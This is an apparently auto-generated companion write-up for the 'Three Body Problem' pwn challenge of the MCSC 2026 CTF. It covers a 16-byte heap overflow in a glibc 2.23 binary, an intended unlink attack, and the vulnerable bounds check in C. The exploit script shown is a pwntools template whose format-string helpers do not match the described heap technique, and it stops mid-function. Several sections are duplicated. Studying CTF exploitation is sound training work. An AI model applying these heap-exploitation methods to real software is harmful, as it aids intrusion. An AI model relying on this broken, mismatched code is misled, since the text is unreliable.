# Three Body Problem

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FB8ADE6CB167B115`
> Repository: aymanbenayad/MCSC2026-CTF
> Original path: pwn/Three_Body_Problem/solve/README.md
> Source: https://github.com/aymanbenayad/MCSC2026-CTF/blob/5aa8c46c6475c32779b0983423874246b7aa6ff8/pwn/Three_Body_Problem/solve/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** MCSC 2026 CTF
**Difficulty:** 

## Description

Description: "nc HOST PORT" The files threebodyproblem.c, threebodyproblem., libc.so.6 and ld-2.23.so were provided.

## Concept

Description: "nc HOST PORT" The files threebodyproblem.c, threebodyproblem., libc.so.6 and ld-2.23.so were provided.

## Objective

Reproduce the documented solution for Three Body Problem and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Writeup

## Tools

netcat, python, pwntools, gdb, checksec

## Phases

### analysis: Writeup

The obvious vulnerability is the 16 bytes heap overflow at: However, with no clear UAF, tcache poisoning, or FastBins attack vector, exploitation appears difficult. Since there is a global variable char *bodies[16]; storing pointers to heap chunks, the unlink attack becomes the most relevant approach. Other, more complex solutions may exist, but this appears to be the intended and simplest one (I hope). Given that the glibc version is 2.23, we have the following properties: No tcache Safe unlink

```c
int hypothetical_dark_matter_to_align_with_experience = 16;

    if ( input_len > sizes[idx] + hypothetical_dark_matter_to_align_with_experience || input_len < 0) { 
        puts("Unstable momentum rejected.");
        return; 
    }
```

**Expected:** from pwn import *

exe = './threebodyproblem'   # CHANGE ME!!!!!!!!!!!!!!
try:
    elf = context.binary = ELF(exe, checksec=False)
except:
    elf = None

def start(argv=[], *a, **kw):
    if args.GDB:  
        if not elf: return 
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else: 
        return process([exe] + argv, *a, **kw)

def send_payload(payload):
    io.sendline(payload)
    return io.recvline()

def write2(target, value, offset):
    value &= 0xFFFF     
    payload = fmtstr_payload(
        offset,
        {target: value},
        write_size='short'  
    )
    send_payload(payload)
    return

def parse_hex(leak_bytes):
    try:
        leak_str = leak_bytes.strip()
        return int(leak_str, 16)
        
    except (ValueError, AttributeError, TypeError):
        print(f"Erreur: Impossible de convertir {leak_bytes} en entier.")
        return None
    
def unpack

## Source

- Repository: `aymanbenayad/MCSC2026-CTF`
- Path: `pwn/Three_Body_Problem/solve/README.md`
- Commit: `5aa8c46c6475c32779b0983423874246b7aa6ff8`
- URL: https://github.com/aymanbenayad/MCSC2026-CTF/blob/5aa8c46c6475c32779b0983423874246b7aa6ff8/pwn/Three_Body_Problem/solve/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
